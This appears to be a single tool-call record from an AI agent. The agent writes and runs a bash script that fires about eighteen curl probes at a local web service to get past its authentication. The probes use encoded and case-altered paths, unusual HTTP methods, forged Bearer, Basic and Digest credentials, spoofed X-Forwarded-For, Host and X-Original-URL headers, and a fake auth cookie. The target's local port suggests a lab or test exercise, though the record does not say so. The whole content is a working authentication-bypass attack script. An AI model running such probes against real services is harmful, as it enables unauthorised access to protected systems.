# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003c\u003c 'EOF' \u003e /tmp/bypass_test.sh\n#!/bin/bash\nT=http://127.0.0.1:32852\nshow(){ printf '== %s\\n' \"$1\"; shift; curl -s -o /tmp/r.txt -w '%{http_code} %{size_download}\\n' \"$@\"; head -c 200 /tmp/r.txt | tr -d '\\n'; echo; echo; }\nshow \"POST /\" -X POST $T/\nshow \"GET /%69ndex.php\" --path-as-is $T/%69ndex.php\nshow \"GET /./\" --path-as-is $T/./\nshow \"GET //\" --path-as-is $T//\nshow \"GET /index.php.\" --path-as-is $T/index.php.\nshow \"GET /INDEX.PHP\" $T/INDEX.PHP\nshow \"GET /index.html\" $T/index.html\nshow \"Bearer admin\" -H 'Authorization: Bearer admin' $T/\nshow \"Bearer empty\" -H 'Authorization: Bearer' $T/\nshow \"XFF+Basic\" -H 'Authorization: Basic YWRtaW46YWRtaW4=' -H 'X-Forwarded-For: 127.0.0.1' $T/\nshow \"Host localhost\" -H 'Authorization: Basic YWRtaW46YWRtaW4=' -H 'Host: localhost' $T/\nshow \"X-Original-URL\" -H 'X-Original-URL: /index.php' $T/\nshow \"HTTP/1.0\" --http1.0 $T/\nshow \"OPTIONS\" -X OPTIONS $T/\nshow \"HEAD\" -I $T/\nshow \"Digest\" -H 'Authorization: Digest username=\"admin\"' $T/\nshow \"Basic+Cookie\" -H 'Authorization: Basic dXNlcjpwYXNz' -H 'Cookie: auth=1' $T/\nshow \"GET /index.php?\" $T/index.php?\nEOF\nbash /tmp/bypass_test.sh"},"identifier":"curl_bypass_variants"}
```

